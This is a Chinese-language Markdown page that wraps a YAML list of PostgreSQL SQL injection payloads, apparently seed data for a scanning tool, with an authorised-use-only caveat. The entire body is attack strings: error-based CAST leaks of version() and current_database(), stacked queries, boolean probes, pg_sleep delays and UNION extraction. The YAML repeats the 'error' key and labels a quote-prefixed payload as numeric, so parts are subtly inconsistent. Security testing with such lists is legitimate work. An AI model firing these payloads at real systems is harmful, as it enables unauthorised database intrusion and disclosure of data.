# PostgreSQL SQL 注入载荷

按 DBMS 标记的 PostgreSQL 报错、堆叠与类型转换载荷。

字段说明：`raw` 为载荷字符串，`ctx` 为适用上下文，`dbms` 为目标数据库，`indicator` 为响应命中特征，其余字段为上游分组的变体标注。载荷仅用于已授权目标，发送前先确认授权范围与影响预算。

```yaml
# PostgreSQL-specific SQLi payloads
seeds:
  sqli:
    error:
      - raw: "' AND 1=CAST((SELECT version()) AS int)-- "
        dbms: "PostgreSQL"
        ctx: ["string"]
      - raw: "1; SELECT 1/0-- "
        dbms: "PostgreSQL"
        ctx: ["numeric"]
      - raw: "' UNION SELECT NULL::int, NULL-- "
        dbms: "PostgreSQL"
        ctx: ["string"]
    boolean_true:
      - raw: "' AND (SELECT 1)=1-- "
        dbms: "PostgreSQL"
        ctx: ["string"]
      - raw: "1 AND (SELECT 1)=1-- "
        dbms: "PostgreSQL"
        ctx: ["numeric"]
    boolean_false:
      - raw: "' AND (SELECT 1)=2-- "
        dbms: "PostgreSQL"
        ctx: ["string"]
      - raw: "1 AND (SELECT 1)=2-- "
        dbms: "PostgreSQL"
        ctx: ["numeric"]
    error:
      - raw: "' AND 1=CAST((SELECT current_database()) AS int)-- "
        dbms: "PostgreSQL"
        ctx: ["string"]
      - raw: "1' AND 1=CAST((SELECT version()) AS int)-- "
        dbms: "PostgreSQL"
        ctx: ["numeric"]
      - raw: "'; SELECT 1/0-- "
        dbms: "PostgreSQL"
        ctx: ["string"]
    time_postgres:
      - raw: "'; SELECT pg_sleep(3)-- "
        dbms: "PostgreSQL"
      - raw: "1' AND pg_sleep(3)-- "
        dbms: "PostgreSQL"
    union:
      - raw: "' UNION SELECT current_database(),2-- "
        dbms: "PostgreSQL"
        ctx: ["string"]
      - raw: "' UNION SELECT version(),2-- "
        dbms: "PostgreSQL"
        ctx: ["string"]
```

整理自 aimy-skill 的 `payload_seeds/postgresql.yml`（MIT，Copyright (c) 2026 yangdada863）。原 YAML 内容未改动，仅包入 Markdown。来源与许可见 `docs/third-party/aimy-skill/`。
